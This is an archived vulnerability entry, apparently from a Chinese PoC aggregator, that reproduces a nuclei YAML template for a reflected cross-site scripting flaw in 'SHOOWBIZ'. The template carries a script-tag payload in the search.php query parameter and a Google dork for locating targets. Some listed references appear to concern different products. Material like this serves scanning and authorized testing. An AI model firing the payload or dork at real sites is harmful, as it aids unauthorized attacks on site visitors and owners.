---
title: 'shoowbiz-xss: SHOOWBIZ - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SHOOWBIZ
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/shoowbiz-xss.yaml
biupoc_url: https://poc.biu.life/ti/zgeky3mMCQmePly59RQK3snZjk0bJ0T10qwPFXH6M0Y0HRgXD0c-w1ENAcpHtfCse_1NTKko-NAGMteKwEYg6rlGLciD
references:
- https://www.packetstorm.news/files/2009-08/32
- https://www.zerosday.com/post/papers/2daybiz-custom-t-shirt-design-sql-injection-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-showbiz-pro-responsive-teaser-arbitrary-file-upload-1-7-1/
- https://www.exploit-db.com/exploits/35385
---

# shoowbiz-xss: SHOOWBIZ - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zgeky3mMCQmePly59RQK3snZjk0bJ0T10qwPFXH6M0Y0HRgXD0c-w1ENAcpHtfCse_1NTKko-NAGMteKwEYg6rlGLciD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SHOOWBIZ
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cross-Site Scripting, is a type of security vulnerability commonly found in web applications. It occurs when an attacker injects malicious scripts (typically written in JavaScript) into web pages viewed by other users.

## PoC

```yaml
id: shoowbiz-xss

info:
  name: SHOOWBIZ - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Cross-Site Scripting, is a type of security vulnerability commonly found in web applications. It occurs when an attacker injects malicious scripts (typically written in JavaScript) into web pages viewed by other users.
  reference:
    - https://www.exploitalert.com/view-details.html?id=36000
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:"search.php?q="
  tags: shoowbiz,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/search.php?q=%3CScRipT%3Ealert(document.domain);%3C/ScRipT%3E"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "<ScRipT>alert(document.domain);</ScRipT>")'
          - 'contains(body, "Search result in")'
        condition: and
# digest: 4a0a00473045022100e0b9aed00156e1a60931821de97c9df4d4dc82fc5ed48b5d186cdb6dd5ce367902202c126a5814131de2e6bf5065aac66e2d456e90decbbff7e3e98e651a28d0e182:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shoowbiz-xss-shoowbiz-cross-site-scripting.yaml`](../../pocs/2025/2025_shoowbiz-xss-shoowbiz-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/shoowbiz-xss.yaml
- https://www.packetstorm.news/files/2009-08/32
- https://www.zerosday.com/post/papers/2daybiz-custom-t-shirt-design-sql-injection-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-showbiz-pro-responsive-teaser-arbitrary-file-upload-1-7-1/
- https://www.exploit-db.com/exploits/35385
